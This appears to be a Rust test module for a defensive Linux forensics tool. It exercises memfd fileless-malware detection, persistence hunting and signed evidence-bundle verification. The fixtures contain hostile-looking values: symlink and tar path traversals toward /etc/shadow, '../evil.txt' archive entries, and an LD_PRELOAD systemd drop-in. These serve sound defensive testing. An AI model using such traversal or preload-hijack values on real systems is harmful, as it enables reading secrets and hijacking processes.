        assert!(snap1
            .fileless_markers
            .iter()
            .any(|m| m.kind == FilelessMarkerKind::MemfdOpenFd));
        assert!(!snap1.warnings.is_empty());

        let snap3 = all.iter().find(|s| s.pid == 1003).expect("snap 1003");
        if eacces_enforced {
            assert!(snap3.environ.is_empty());
            assert!(snap3.maps.is_empty());
            assert!(snap3.open_fds.is_empty());
            assert!(snap3.warnings.len() >= 4);
        }

        // Restore permissions so TempDir cleans up cleanly
        let _ = fs::set_permissions(&p3_status, fs::Permissions::from_mode(0o600));
        let _ = fs::set_permissions(&p3_environ, fs::Permissions::from_mode(0o600));
        let _ = fs::set_permissions(&p3_maps, fs::Permissions::from_mode(0o600));
        let _ = fs::set_permissions(&p3_fd, fs::Permissions::from_mode(0o700));
    }

    // =========================================================================
    // Test 29: ProcInspector memfd with spaces, Unicode, weird names & (deleted)
    // =========================================================================
    #[test]
    fn proc_inspector_memfd_spaces_unicode_and_deleted_suffix_variants() {
        assert!(is_memfd_marker("memfd:payload"));
        assert!(is_memfd_marker("/memfd: (deleted)"));
        assert!(is_memfd_marker("/memfd:stage 2 🚀 日本語 (deleted)"));
        assert!(is_memfd_marker("/memfd:nospace(deleted)"));
        assert!(is_deleted_marker("/memfd:stage 2 🚀 日本語 (deleted)"));
        assert!(is_deleted_marker("/memfd:nospace(deleted)"));
        assert!(!is_memfd_marker("/usr/bin/python3"));

        let dir = TempDir::new().expect("tempdir");
        let pid_dir = dir.path().join("5150");
        let fd_dir = pid_dir.join("fd");
        let backing = dir.path().join("_backing");
        fs::create_dir_all(&fd_dir).expect("fd dir");
        fs::create_dir_all(&backing).expect("backing");

        let payload = b"\x7fELFunicode_memfd_payload_bytes";
        let weird_file = backing.join("memfd:evil payload 🚀 日本語 (deleted)");
        fs::write(&weird_file, payload).expect("write weird memfd");
        symlink(&weird_file, pid_dir.join("exe")).expect("symlink exe");
        symlink(&weird_file, fd_dir.join("7")).expect("symlink fd 7");

        let maps = "\
550000000000-550000004000 r-xp 00000000 00:01 11 /memfd:evil payload 🚀 日本語 (deleted)
550000010000-550000012000 r-xp 00000000 00:01 12 /memfd: (deleted)
550000020000-550000022000 r-xp 00000000 00:01 13 /memfd:tight(deleted)
";
        fs::write(pid_dir.join("maps"), maps).expect("write maps");

        let snap = ProcInspector::with_proc_root(dir.path())
            .inspect_pid(5150)
            .expect("inspect weird memfd");
        assert!(snap.exe_is_memfd);
        assert!(snap.exe_deleted);
        assert_eq!(snap.maps.len(), 3);
        assert!(snap.maps.iter().all(|r| r.is_memfd && r.is_deleted));
        assert_eq!(
            snap.maps[0].pathname.as_deref(),
            Some("/memfd:evil payload 🚀 日本語 (deleted)")
        );
        assert_eq!(snap.maps[1].pathname.as_deref(), Some("/memfd: (deleted)"));
        assert_eq!(
            snap.maps[2].pathname.as_deref(),
            Some("/memfd:tight(deleted)")
        );
        assert!(snap
            .captured_images
            .iter()
            .any(|img| img.source == "exe" && img.blake3 == blake3_digest_str(payload)));
        assert!(snap
            .open_fds
            .iter()
            .any(|fd| fd.fd == 7 && fd.is_memfd && fd.is_deleted));
    }

    // =========================================================================
    // Test 30: ProcInspector malformed maps (start > end, bad perms/dev) & empty files
    // =========================================================================
    #[test]
    fn proc_inspector_malformed_maps_and_empty_proc_files() {
        let malformed_maps = "\
short line
00400000-00401000 r-xp
zzzz-00401000 r-xp 00000000 08:01 1 /bin/bad_start
00400000-zzzz r-xp 00000000 08:01 1 /bin/bad_end
00400000 r-xp 00000000 08:01 1 /bin/no_dash
00500000-00400000 r-xp 00000000 08:01 1 /bin/inverted_start_gt_end
00400000-00401000 rx 00000000 08:01 1 /bin/short_perms
00400000-00401000 rwxq 00000000 08:01 1 /bin/bad_shared_char
00400000-00401000 zzzp 00000000 08:01 1 /bin/bad_perm_chars
00400000-00401000 r-xp nothex 08:01 1 /bin/bad_offset
00400000-00401000 r-xp 00000000 baddev 1 /bin/bad_dev
00400000-00401000 r-xp 00000000 08:01 notnum /bin/bad_inode
00400000-00400000 r--p 00000000 00:00 0
7f0000000000-7f0000002000 rwxp 00000000 00:00 0
";
        let regions = parse_proc_maps(malformed_maps);
        assert_eq!(regions.len(), 2);
        assert_eq!(regions[0].size_bytes, 0);
        assert_eq!(regions[0].pathname, None);
        assert!(regions[0].is_anonymous);
        assert_eq!(regions[1].size_bytes, 0x2000);
        assert!(regions[1].is_executable && regions[1].is_writable && regions[1].is_anonymous);

        // Empty files across all /proc/<pid> surfaces must parse cleanly without panic
        let dir = TempDir::new().expect("tempdir");
        let pid_dir = dir.path().join("4040");
        fs::create_dir_all(pid_dir.join("fd")).expect("mkdir");
        fs::write(pid_dir.join("status"), b"NoNewPrivs:\tinvalid\n").expect("status");
        fs::write(pid_dir.join("cmdline"), b"").expect("cmdline");
        fs::write(pid_dir.join("environ"), b"").expect("environ");
        fs::write(pid_dir.join("maps"), b"").expect("maps");

        let snap = ProcInspector::with_proc_root(dir.path())
            .inspect_pid(4040)
            .expect("inspect empty files");
        assert!(snap.cmdline.is_empty());
        assert!(snap.environ.is_empty());
        assert!(snap.maps.is_empty());
        assert!(snap.open_fds.is_empty());
        assert_eq!(snap.status.no_new_privs, None);
        assert!(parse_proc_cmdline(b"").is_empty());
        assert!(parse_proc_cmdline(b"\0").is_empty());
    }

    // =========================================================================
    // Test 31: PersistenceHunter blocks intermediate-dir symlink escapes, relative
    //          traversal escapes, and broken symlinks cleanly
    // =========================================================================
    #[test]
    fn persistence_blocks_intermediate_dir_symlink_escapes_relative_escapes_and_broken_links() {
        let root_dir = TempDir::new().expect("rootfs");
        let outside = TempDir::new().expect("outside");

        // Secret files outside rootfs that MUST NEVER be read!
        write_fixture_file(
            outside.path(),
            "secret_cron",
            b"* * * * * root /bin/secret\n",
        );
        write_fixture_file(
            outside.path(),
            "authorized_keys",
            b"ssh-ed25519 AAAA_HOST_SECRET root@host\n",
        );

        let root = root_dir.path();
        fs::create_dir_all(root.join("etc/profile.d")).expect("profile.d");
        fs::create_dir_all(root.join("etc/systemd/system")).expect("systemd");
        fs::create_dir_all(root.join("home/bob")).expect("bob");

        // 1. Directory symlink `etc/cron.d -> outside` (MUST NOT descend outside rootfs!)
        symlink(outside.path(), root.join("etc/cron.d")).expect("cron.d escape symlink");
        // 2. Intermediate parent symlink `home/bob/.ssh -> outside` (MUST NOT read outside authorized_keys!)
        symlink(outside.path(), root.join("home/bob/.ssh")).expect(".ssh escape symlink");
        // 3. Relative escape symlink `etc/profile.d/rel_escape.sh -> ../../../../etc/shadow`
        symlink(
            "../../../../etc/shadow",
            root.join("etc/profile.d/rel_escape.sh"),
        )
        .expect("relative escape symlink");
        // 4. Broken file symlink and broken directory symlink
        symlink(
            "/nonexistent/missing.service",
            root.join("etc/systemd/system/broken.service"),
        )
        .expect("broken file symlink");
        symlink("/nonexistent/missing_dir", root.join("etc/cron.daily"))
            .expect("broken dir symlink");

        let hunter = PersistenceHunter::with_root(root);
        let report = hunter.hunt(None).expect("hunt");

        // Secret files from `outside` MUST NEVER appear in artifacts or snippets
        assert!(
            !report
                .artifacts
                .iter()
                .any(|a| a.relative_path.contains("secret_cron")),
            "must NOT descend into symlinked directory outside rootfs"
        );
        assert!(
            !report
                .artifacts
                .iter()
                .any(|a| a.relative_path == "/home/bob/.ssh/authorized_keys"),
            "must NOT traverse symlinked intermediate `.ssh` directory outside rootfs"
        );
        assert!(
            !report.warnings.is_empty(),
            "escaping directory symlinks should emit warnings"
        );

        // Relative escape symlink recorded safely (unreadable) and flagged SuspiciousSymlinkTarget
        let rel_art = report
            .artifacts
            .iter()
            .find(|a| a.relative_path == "/etc/profile.d/rel_escape.sh")
            .expect("relative escape symlink recorded");
        assert!(!rel_art.content_readable);
        assert!(rel_art
            .suspicious_indicators
            .iter()
            .any(|i| i.kind == SuspiciousIndicatorKind::SuspiciousSymlinkTarget));

        // Broken symlink recorded safely with symlink_target preserved and zero panic
        let broken_art = report
            .artifacts
            .iter()
            .find(|a| a.relative_path == "/etc/systemd/system/broken.service")
            .expect("broken symlink recorded");
        assert!(!broken_art.content_readable);
        assert_eq!(
            broken_art.symlink_target.as_deref(),
            Some("/nonexistent/missing.service")
        );
    }

    // =========================================================================
    // Test 32: PersistenceHunter empty baseline vs non-empty, identical baseline,
    //          and full Added/Modified/PermissionsChanged/Removed diffs
    // =========================================================================
    #[test]
    fn persistence_empty_identical_and_full_crud_baseline_diffs() {
        let empty_root = TempDir::new().expect("empty root");
        let empty_hunter = PersistenceHunter::with_root(empty_root.path());
        let empty_baseline = empty_hunter.capture_baseline().expect("empty baseline");
        assert!(empty_baseline.entries.is_empty());
        let empty_report = empty_hunter
            .hunt(Some(&empty_baseline))
            .expect("hunt empty");
        assert!(empty_report.artifacts.is_empty());
        assert!(empty_report.findings.is_empty());

        // Populated rootfs vs empty baseline -> every file is Added
        let root_dir = make_clean_rootfs_fixture();
        let hunter = PersistenceHunter::with_root(root_dir.path());
        let all_added = hunter.hunt(Some(&empty_baseline)).expect("all added");
        assert_eq!(all_added.findings.len(), all_added.artifacts.len());
        assert!(all_added
            .findings
            .iter()
            .all(|f| f.change == PersistenceChangeKind::Added));

        // Identical baseline -> 0 diffs
        let base = hunter.capture_baseline().expect("base");
        let zero_diff = hunter.hunt(Some(&base)).expect("zero diff");
        assert!(zero_diff.findings.is_empty());

        // Non-empty baseline vs empty rootfs -> every baseline file is Removed
        let all_removed = empty_hunter.hunt(Some(&base)).expect("all removed");
        assert_eq!(all_removed.findings.len(), base.entries.len());
        assert!(all_removed
            .findings
            .iter()
            .all(|f| f.change == PersistenceChangeKind::Removed));
    }

    // =========================================================================
    // Test 33: PersistenceHunter cron/systemd/ld.so.preload/eBPF edge cases & EACCES
    // =========================================================================
    #[test]
    fn persistence_edge_cases_comment_only_preload_nested_bpf_and_unreadable_eacces() {
        let root_dir = make_clean_rootfs_fixture();
        let root = root_dir.path();
        let hunter = PersistenceHunter::with_root(root);
        let base = hunter.capture_baseline().expect("base");

        // Comment-only /etc/ld.so.preload: no DynamicLinkerHijack indicator, yet Critical Added vs baseline
        write_fixture_file(root, "etc/ld.so.preload", b"# disabled preload\n\n");
        // Nested eBPF pin
        write_fixture_file(root, "sys/fs/bpf/nested/sub/prog_pin", b"BPF_PIN");
        // Setuid systemd drop-in with LD_PRELOAD + ExecStartPre
        let dropin_rel = "etc/systemd/system/payments.service.d/10-hook.conf";
        write_fixture_file(
            root,
            dropin_rel,
            b"[Service]\nEnvironment=LD_PRELOAD=/lib/x.so\nExecStartPre=/usr/bin/id\n",
        );
        fs::set_permissions(root.join(dropin_rel), fs::Permissions::from_mode(0o4755))
            .expect("setuid");

        // Unreadable file and unreadable directory
        let locked_file = root.join("etc/cron.d/locked_job");
        write_fixture_file(root, "etc/cron.d/locked_job", b"* * * * * root id\n");
        let locked_dir = root.join("etc/cron.hourly");
        fs::create_dir_all(&locked_dir).expect("cron.hourly");
        write_fixture_file(root, "etc/cron.hourly/hidden", b"#!/bin/sh\n");
        fs::set_permissions(&locked_file, fs::Permissions::from_mode(0o000)).expect("chmod file");
        fs::set_permissions(&locked_dir, fs::Permissions::from_mode(0o000)).expect("chmod dir");

        let eacces_enforced = File::open(&locked_file)
            .err()
            .is_some_and(|e| e.kind() == std::io::ErrorKind::PermissionDenied);

        let no_base_report = hunter.hunt(None).expect("no-base hunt");
        let preload_art = no_base_report
            .artifacts
            .iter()
            .find(|a| a.relative_path == "/etc/ld.so.preload")
            .expect("preload artifact");
        assert!(preload_art.suspicious_indicators.is_empty());

        let base_report = hunter.hunt(Some(&base)).expect("base hunt");
        let preload_finding = base_report
            .findings
            .iter()
            .find(|f| f.relative_path == "/etc/ld.so.preload")
            .expect("preload added finding");
        assert_eq!(preload_finding.severity, OcsfSeverityId::Critical);

        assert!(base_report
            .findings
            .iter()
            .any(|f| f.relative_path == "/sys/fs/bpf/nested/sub/prog_pin"
                && f.severity == OcsfSeverityId::Critical));

        let dropin_art = base_report
            .artifacts
            .iter()
            .find(|a| a.relative_path == format!("/{dropin_rel}"))
            .expect("dropin artifact");
        let ind_kinds: Vec<SuspiciousIndicatorKind> = dropin_art
            .suspicious_indicators
            .iter()
            .map(|i| i.kind)
            .collect();
        assert!(ind_kinds.contains(&SuspiciousIndicatorKind::SystemdExecOverride));
        assert!(ind_kinds.contains(&SuspiciousIndicatorKind::DynamicLinkerHijack));
        assert!(ind_kinds.contains(&SuspiciousIndicatorKind::SuidOrSgidBit));

        if eacces_enforced {
            let locked_art = base_report
                .artifacts
                .iter()
                .find(|a| a.relative_path == "/etc/cron.d/locked_job")
                .expect("unreadable file still recorded with metadata hash");
            assert!(!locked_art.content_readable);
            assert!(base_report.warnings.len() >= 2);
        }

        let _ = fs::set_permissions(&locked_file, fs::Permissions::from_mode(0o600));
        let _ = fs::set_permissions(&locked_dir, fs::Permissions::from_mode(0o700));
    }

    // =========================================================================
    // Test 34: Bundle corrupted gzip, truncated tar.gz, raw ../ traversal & hardlinks
    // =========================================================================
    #[test]
    fn bundle_rejects_corrupted_gzip_truncated_tar_raw_traversal_and_hardlinks() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();
        let (subgraph, finding, _) = build_sample_graph_and_finding();

        let built = ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bh-07",
            1_798_234_810_000,
            finding,
            subgraph,
        )
        .build_in_memory(&sk)
        .expect("build");

        // 1. Empty & corrupted gzip bytes
        assert!(verify_forensic_bundle_bytes(&[], &vk).is_err());
        assert!(verify_forensic_bundle_bytes(b"corrupted non-gzip garbage bytes", &vk).is_err());

        // 2. Truncated .tar.gz at multiple cut points
        for frac in [10usize, 50, 90] {
            let cut = (built.tar_gz_bytes.len() * frac) / 100;
            assert!(verify_forensic_bundle_bytes(&built.tar_gz_bytes[..cut], &vk).is_err());
        }

        // 3. Valid gzip wrapping truncated raw tar header
        let trunc_tar_gz = gzip_bytes(&[0x41u8; 100]);
        assert!(verify_forensic_bundle_bytes(&trunc_tar_gz, &vk).is_err());

        // 4. Raw `../evil.txt` path traversal inside tar.gz
        let trav_tar_gz = gzip_bytes(&build_raw_tar_bytes(&[("../evil.txt", b'0', b"pwned")]));
        let err = verify_forensic_bundle_bytes(&trav_tar_gz, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::UnsafeArchivePath(_)));

        // 5. Raw `../evil_dir/` directory traversal inside tar.gz
        let dir_trav_tar_gz = gzip_bytes(&build_raw_tar_bytes(&[("../evil_dir/", b'5', b"")]));
        let err = verify_forensic_bundle_bytes(&dir_trav_tar_gz, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::UnsafeArchivePath(_)));

        // 6. Hardlink entry inside tar.gz
        let hardlink_tar_gz = gzip_bytes(&build_raw_tar_bytes(&[("link.txt", b'1', b"")]));
        let err = verify_forensic_bundle_bytes(&hardlink_tar_gz, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::UnsafeArchivePath(_)));

        // 7. validate_archive_path rejects trailing slash and double slash
        assert!(validate_archive_path("artifacts/").is_err());
        assert!(validate_archive_path("artifacts//file.bin").is_err());
        assert!(validate_archive_path("a\0b").is_err());
    }

    // =========================================================================
    // Test 35: Bundle tampered manifest sig, size mismatch & DSSE subject mismatch
    // =========================================================================
    #[test]
    fn bundle_rejects_tampered_manifest_sig_size_mismatch_and_dsse_subject_tamper() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();
        let (subgraph, finding, _) = build_sample_graph_and_finding();

        let built = ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bh-07",
            1_798_234_810_000,
            finding.clone(),
            subgraph,
        )
        .add_extra_artifact(ExtraArtifactInput {
            label: "blob.txt".to_owned(),
            protocol_kind: PersistenceArtifactKind::CowOverlayDiff,
            path_or_id: "/app/blob.txt".to_owned(),
            bytes: b"original".to_vec(),
            captured_at_ms: 1_798_234_810_500,
        })
        .build_in_memory(&sk)
        .expect("build");

        // 1. Tampered manifest signature (Merkle root stays valid, sig flipped)
        let bad_sig = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            let mut m: ForensicBundleManifestV1 =
                serde_json::from_slice(map.get(ARCHIVE_PATH_MANIFEST).expect("manifest"))
                    .expect("parse");
            let mut sig_bytes = m.sig.into_bytes();
            let last = sig_bytes.len() - 1;
            sig_bytes[last] = if sig_bytes[last] == b'A' { b'B' } else { b'A' };
            m.sig = String::from_utf8(sig_bytes).expect("utf8");
            map.insert(
                ARCHIVE_PATH_MANIFEST.to_owned(),
                serde_json::to_vec_pretty(&m).expect("ser"),
            );
        });
        assert!(matches!(
            verify_forensic_bundle_bytes(&bad_sig, &vk),
            Err(ForensicsError::Protocol(_))
        ));

        // 2. Entry size mismatch (append extra byte to archived artifact)
        let bad_size = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            let key = map
                .keys()
                .find(|k| k.starts_with("artifacts/extra/"))
                .expect("extra")
                .clone();
            map.get_mut(&key).expect("mut").push(b'!');
        });
        assert!(matches!(
            verify_forensic_bundle_bytes(&bad_size, &vk),
            Err(ForensicsError::EntrySizeMismatch { .. })
        ));

        // 3. DSSE statement with mismatched subject sha256 digest (even when validly signed!)
        let mut bad_digest = BTreeMap::new();
        bad_digest.insert("sha256".to_owned(), "0".repeat(64));
        let bad_stmt = OcsfFindingStatement {
            statement_type: bulkhead_protocol::IN_TOTO_STATEMENT_V1.to_owned(),
            predicate_type: OCSF_FINDING_DSSE_PREDICATE_V1.to_owned(),
            subject: vec![bulkhead_protocol::Subject {
                name: format!("ocsf://finding/{}", finding.finding_uid),
                digest: bad_digest,
            }],
            predicate: finding,
        };
        let bad_env = bulkhead_protocol::sign_dsse_statement(
            bulkhead_protocol::DSSE_IN_TOTO_PAYLOAD_TYPE,
            &bad_stmt,
            &sk,
        )
        .expect("sign");
        assert!(matches!(
            verify_ocsf_finding_dsse(&bad_env, &vk),
            Err(ForensicsError::IntegrityViolation(_))
        ));
    }

    // =========================================================================
    // Test 36: EU CRA exact 24h boundary (23h59m59s vs 24h00m00s vs 24h01m) & clock skew
    // =========================================================================
    #[test]
    fn bundle_eu_cra_exact_24h_boundaries_and_clock_skew() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();
        let detected = 1_798_234_810_000u64;

        // 23h 59m 59s -> compliant
        let (sg, f, _) = build_sample_graph_and_finding();
        let h23_59_59 =
            ForensicBundleBuilder::new("spiffe://acme.prod/ns/sec/sa/bh-07", detected, f, sg)
                .with_generated_at_ms(detected + (23 * 3600 + 59 * 60 + 59) * 1_000)
                .build_in_memory(&sk)
                .expect("23h59m59s");
        assert!(h23_59_59.eu_cra_bundle.within_24h_sla);
        assert!(h23_59_59.manifest.within_24h_sla);
        verify_forensic_bundle_bytes(&h23_59_59.tar_gz_bytes, &vk).expect("verify 23h59m59s");

        // Exact 24h 00m 00s -> inclusive boundary compliant
        let (sg, f, _) = build_sample_graph_and_finding();
        let h24_00_00 =
            ForensicBundleBuilder::new("spiffe://acme.prod/ns/sec/sa/bh-07", detected, f, sg)
                .with_generated_at_ms(detected + 24 * 3600 * 1_000)
                .build_in_memory(&sk)
                .expect("24h00m00s");
        assert!(h24_00_00.eu_cra_bundle.within_24h_sla);
        assert!(h24_00_00.manifest.within_24h_sla);
        verify_forensic_bundle_bytes(&h24_00_00.tar_gz_bytes, &vk).expect("verify 24h00m00s");

        // 24h 01m 00s -> overdue (within_24h_sla == false)
        let (sg, f, _) = build_sample_graph_and_finding();
        let h24_01_00 =
            ForensicBundleBuilder::new("spiffe://acme.prod/ns/sec/sa/bh-07", detected, f, sg)
                .with_generated_at_ms(detected + (24 * 3600 + 60) * 1_000)
                .build_in_memory(&sk)
                .expect("24h01m00s");
        assert!(!h24_01_00.eu_cra_bundle.within_24h_sla);
        assert!(!h24_01_00.manifest.within_24h_sla);
        verify_forensic_bundle_bytes(&h24_01_00.tar_gz_bytes, &vk).expect("verify 24h01m00s");

        // Clock skew: generated_at_ms < detected_at_ms (NO unsigned underflow panic!)
        let (sg, f, _) = build_sample_graph_and_finding();
        let skewed_gen = detected - 60_000;
        let expected_skew_sla = EuCraIncidentBundleV1::compute_within_24h_sla(detected, skewed_gen);
        let skewed =
            ForensicBundleBuilder::new("spiffe://acme.prod/ns/sec/sa/bh-07", detected, f, sg)
                .with_generated_at_ms(skewed_gen)
                .build_in_memory(&sk)
                .expect("clock skew must not panic");
        assert_eq!(skewed.eu_cra_bundle.within_24h_sla, expected_skew_sla);
        assert_eq!(skewed.manifest.within_24h_sla, expected_skew_sla);
        verify_forensic_bundle_bytes(&skewed.tar_gz_bytes, &vk).expect("verify skewed bundle");

        // Extreme clock skew: detected = u64::MAX, generated = 0 (NO overflow or underflow!)
        let (sg, f, _) = build_sample_graph_and_finding();
        let extreme_expected = EuCraIncidentBundleV1::compute_within_24h_sla(u64::MAX, 0);
        let extreme =
            ForensicBundleBuilder::new("spiffe://acme.prod/ns/sec/sa/bh-07", u64::MAX, f, sg)
                .with_generated_at_ms(0)
                .build_in_memory(&sk)
                .expect("extreme clock skew must not panic");
        assert_eq!(extreme.eu_cra_bundle.within_24h_sla, extreme_expected);
        verify_forensic_bundle_bytes(&extreme.tar_gz_bytes, &vk).expect("verify extreme skew");
    }

    // =========================================================================
    // v0.2.0: Proptest Suite (RFC 6962 BLAKE3 Merkle Determinism, Single-Bit
    //         Tamper Detection, and Safe Path/Traversal Sanitization)
    // =========================================================================

    fn arb_safe_segment() -> impl proptest::strategy::Strategy<Value = String> {
        use proptest::collection::vec;
        use proptest::prelude::*;
        const SAFE_CHARS: &[u8] = b"abcdefghijklmnopqrstuvwxyz0123456789_-";
        vec(0usize..SAFE_CHARS.len(), 1..10).prop_map(|idxs| {
            idxs.into_iter()
                .map(|i| char::from(SAFE_CHARS[i]))
                .collect()
        })
    }

    fn arb_manifest_entries() -> impl proptest::strategy::Strategy<Value = Vec<ManifestEntry>> {
        use proptest::collection::vec;
        use proptest::prelude::*;
        vec(
            (arb_safe_segment(), vec(any::<u8>(), 0..64), any::<u64>()),
            1..18,
        )
        .prop_map(|items| {
            items
                .into_iter()
                .enumerate()
                .map(|(idx, (seg, payload, size_salt))| {
                    let archive_path = format!("artifacts/item_{idx:02}_{seg}.bin");
                    ManifestEntry {
                        archive_path,
                        kind: ManifestEntryKind::ExtraArtifact,
                        blake3: blake3_digest_str(&payload),
                        sha256: bulkhead_protocol::sha256_digest_str(&payload),
                        size_bytes: (payload.len() as u64).wrapping_add(size_salt & 0xffff),
                        truncated: false,
                        origin_path_or_id: None,
                    }
                })
                .collect()
        })
    }

    proptest::proptest! {
        #![proptest_config(proptest::prelude::ProptestConfig {
            cases: 128,
            failure_persistence: None,
            ..proptest::prelude::ProptestConfig::default()
        })]

        #[test]
        fn proptest_merkle_root_deterministic_and_permutation_invariant(
            entries in arb_manifest_entries(),
            rotate_by in 0usize..32usize,
        ) {
            let root1 = compute_merkle_root(&entries);
            let root2 = compute_merkle_root(&entries);
            proptest::prop_assert_eq!(&root1, &root2);
            proptest::prop_assert!(is_valid_blake3_digest(&root1));

            let mut reversed = entries.clone();
            reversed.reverse();
            proptest::prop_assert_eq!(compute_merkle_root(&reversed), root1.clone());

            let mut rotated = entries;
            let shift = rotate_by % rotated.len();
            rotated.rotate_left(shift);
            proptest::prop_assert_eq!(compute_merkle_root(&rotated), root1);
        }

        #[test]
        fn proptest_merkle_root_detects_single_bit_and_field_tamper(
            entries in arb_manifest_entries(),
            target_idx_seed in 0usize..32usize,
            mutation_kind in 0u8..4u8,
            bit_pos in 0u32..64u32,
        ) {
            let original_root = compute_merkle_root(&entries);
            let target_idx = target_idx_seed % entries.len();
            let mut tampered = entries.clone();

            match mutation_kind {
                0 => {
                    // Single-bit flip in size_bytes
                    tampered[target_idx].size_bytes ^= 1u64 << bit_pos;
                }
                1 => {
                    // Single-nibble flip in BLAKE3 hex digest (after "blake3:")
                    let mut bytes = tampered[target_idx].blake3.as_bytes().to_vec();
                    let pos = 7 + (usize::try_from(bit_pos).unwrap_or(0) % 64);
                    bytes[pos] = if bytes[pos] == b'0' { b'1' } else { b'0' };
                    tampered[target_idx].blake3 =
                        String::from_utf8(bytes).expect("valid ascii hex");
                }
                2 => {
                    // Single-nibble flip in SHA-256 hex digest (after "sha256:")
                    let mut bytes = tampered[target_idx].sha256.as_bytes().to_vec();
                    let pos = 7 + (usize::try_from(bit_pos).unwrap_or(0) % 64);
                    bytes[pos] = if bytes[pos] == b'a' { b'b' } else { b'a' };
                    tampered[target_idx].sha256 =
                        String::from_utf8(bytes).expect("valid ascii hex");
                }
                _ => {
                    // Single-character mutation in archive_path
                    tampered[target_idx].archive_path.push('x');
                }
            }

            let tampered_root = compute_merkle_root(&tampered);
            proptest::prop_assert_ne!(
                tampered_root,
                original_root,
                "RFC 6962 BLAKE3 Merkle root MUST change on any single-bit tamper"
            );
        }

        #[test]
        fn proptest_validate_archive_path_accepts_safe_and_rejects_traversal(
            segments in proptest::collection::vec(arb_safe_segment(), 1..6),
            hostile_kind in 0u8..8u8,
        ) {
            let safe = segments.join("/");
            proptest::prop_assert!(
                validate_archive_path(&safe).is_ok(),
                "expected safe relative path `{safe}` to validate"
            );

            let hostile = match hostile_kind {
                0 => format!("../{safe}"),
                1 => format!("{safe}/.."),
                2 => format!("/{safe}"),
                3 => format!("{safe}/"),
                4 => format!("a//{}", segments[0]),
                5 => format!("a\\{}", segments[0]),
                6 => format!("{safe}\0evil"),
                _ => format!("./{safe}"),
            };
            proptest::prop_assert!(
                validate_archive_path(&hostile).is_err(),
                "expected hostile path `{hostile:?}` to be rejected"
            );
        }
    }

    proptest::proptest! {
        #![proptest_config(proptest::prelude::ProptestConfig {
            cases: 64,
            failure_persistence: None,
            ..proptest::prelude::ProptestConfig::default()
        })]

        #[test]
        fn proptest_persistence_overlay_and_extra_artifact_path_sanitization(
            raw_label_bytes in proptest::collection::vec(proptest::prelude::any::<u8>(), 0..96),
            rel_segments in proptest::collection::vec(arb_safe_segment(), 1..4),
            content in proptest::collection::vec(proptest::prelude::any::<u8>(), 1..128),
        ) {
            // 1. Hostile labels passed into ForensicBundleBuilder extra artifacts are ALWAYS
            //    sanitized into strictly valid, traversal-free archive paths that verify cleanly.
            let hostile_label = format!(
                "../../etc/shadow\\{}",
                String::from_utf8_lossy(&raw_label_bytes)
            );
            let sk = test_signing_key(0x55);
            let vk = sk.verifying_key();
            let (sg, finding, _) = build_sample_graph_and_finding();
            let built = ForensicBundleBuilder::new(
                "spiffe://acme.prod/ns/sec/sa/bh-prop",
                1_798_234_810_000,
                finding,
                sg,
            )
            .with_generated_at_ms(1_798_234_820_000)
            .add_extra_artifact(ExtraArtifactInput {
                label: hostile_label,
                protocol_kind: PersistenceArtifactKind::CowOverlayDiff,
                path_or_id: "/overlay/upper/payload".to_owned(),
                bytes: content.clone(),
                captured_at_ms: 1_798_234_815_000,
            })
            .build_in_memory(&sk)
            .expect("sanitized extra artifact must build cleanly");

            for entry in &built.manifest.entries {
                proptest::prop_assert!(
                    validate_archive_path(&entry.archive_path).is_ok(),
                    "manifest path `{}` failed validate_archive_path",
                    entry.archive_path
                );
                proptest::prop_assert!(!entry.archive_path.contains(".."));
            }
            verify_forensic_bundle_bytes(&built.tar_gz_bytes, &vk)
                .expect("bundle with sanitized hostile label must verify");

            // 2. OverlayFS upperdir scan normalizes nested paths safely and confines escaping symlinks.
            let dir = TempDir::new().expect("tempdir");
            let upperdir = dir.path().join("upper");
            let rel_path = rel_segments.join("/");
            write_fixture_file(&upperdir, &rel_path, &content);
            let hunter = PersistenceHunter::with_root(dir.path());
            let report = hunter
                .scan_cow_upperdir(&upperdir, None)
                .expect("overlay scan");
            proptest::prop_assert_eq!(report.artifacts.len(), 1);
            let art = &report.artifacts[0];
            proptest::prop_assert!(art.relative_path.starts_with('/'));
            proptest::prop_assert!(!art.relative_path.contains(".."));
            proptest::prop_assert!(!art.relative_path.contains("//"));
            proptest::prop_assert_eq!(&art.blake3, &blake3_digest_str(&content));
        }
    }
}
